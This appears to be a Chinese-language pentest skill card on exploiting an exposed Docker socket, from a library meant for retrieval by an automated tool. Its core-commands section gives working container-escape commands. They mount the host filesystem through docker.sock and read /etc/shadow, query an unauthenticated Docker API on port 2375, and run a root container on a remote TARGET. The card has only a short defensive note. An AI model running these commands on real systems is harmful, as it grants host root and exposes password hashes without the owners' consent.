---
title: "Docker：Docker Socket 暴露（利用）"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "docker,socket,暴露,利用,next-gen,cloud,docker-daemon-socket-attack,md,｜云安全·攻击利用阶段｜docker,sock,宿主机,root,挂载逃逸一步到位,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/docker-daemon-socket-attack.md"
---

# Docker：Docker Socket 暴露（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：docker.sock = 宿主机 root，挂载逃逸一步到位 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
docker -H unix:///var/run/docker.sock run --rm -v /:/host alpine chroot /host sh -c 'id; cat /etc/shadow'
curl -s http://TARGET:2375/version  # 远程未授权 API
docker -H tcp://TARGET:2375 run -v /:/host alpine chroot /host id
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：docker
- 用 skill_search 检索：daemon-socket
- 用 skill_search 检索：利用
